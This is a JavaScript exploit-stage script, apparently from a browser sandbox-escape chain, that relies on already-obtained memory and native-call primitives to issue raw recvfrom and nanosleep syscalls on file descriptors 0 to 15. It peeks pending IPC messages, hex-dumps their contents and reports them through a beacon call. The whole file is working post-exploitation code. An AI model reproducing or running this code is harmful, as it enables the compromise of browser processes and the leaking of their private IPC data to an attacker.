// probe461 — same-run peek of fds 0..15 (IPC sockets are process-specific).
// probe459/460 were different processes, so fd 3/5 were stale (EBADF). Here a
// single run peeks every fd with MSG_PEEK|MSG_DONTWAIT after triggering page
// traffic; ret>0 is a pending IPC message, 0 is EOF, -1 is no-data/not-socket.
// Rounds: 0 trigger + sleep | 1 peek 0..15 | 2 summary
const SYS = { recvfrom: 29, nanosleep: 240 };
const N = 16, MSG_PEEK = 0x2, MSG_DONTWAIT = 0x80;
let bufs = [], ts = 0;
let rets = [], hexes = [];
function poc_prepare() {
  ts = malloc(16); write64(ts, 0n); write64(ts + 8, 100000000n);
  for (let i = 0; i < N; i++) bufs.push(malloc(0x200));
  try {
    if (typeof window !== 'undefined') {
      window.find('A');
      try { const s = window.getSelection(); if (s && document.body) s.selectAllChildren(document.body); } catch (e) {}
      window.focus(); window.blur(); window.scrollBy(0, 1);
    }
  } catch (e) {}
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 'wait' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const c = [];
    for (let i = 0; i < N; i++) {
      for (let k = 0; k < 0x200; k++) write8(bufs[i] + k, 0);
      c.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [i, bufs[i], 0x200, MSG_PEEK | MSG_DONTWAIT, 0, 0], tag: 'p' + i });
    }
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) return false;
  if (R === 1) {
    for (let i = 0; i < N; i++) {
      rets[i] = n(v[1 + i]);
      let h = '';
      try { if (rets[i] > 0) h = hex_bytes(read_memory(bufs[i], Math.min(rets[i], 0x30), 'pk')); } catch (e) {}
      hexes[i] = h;
    }
    return false;
  }
  const parts = [];
  for (let i = 0; i < N; i++) if (rets[i] !== -1) parts.push(`${i}:${rets[i]}${hexes[i] ? ':' + hexes[i] : ''}`);
  beacon('P461', `hits=${parts.join(',') || 'none'}|all=${rets.join(',')}`);
  return false;
}
function poc_finish() {}
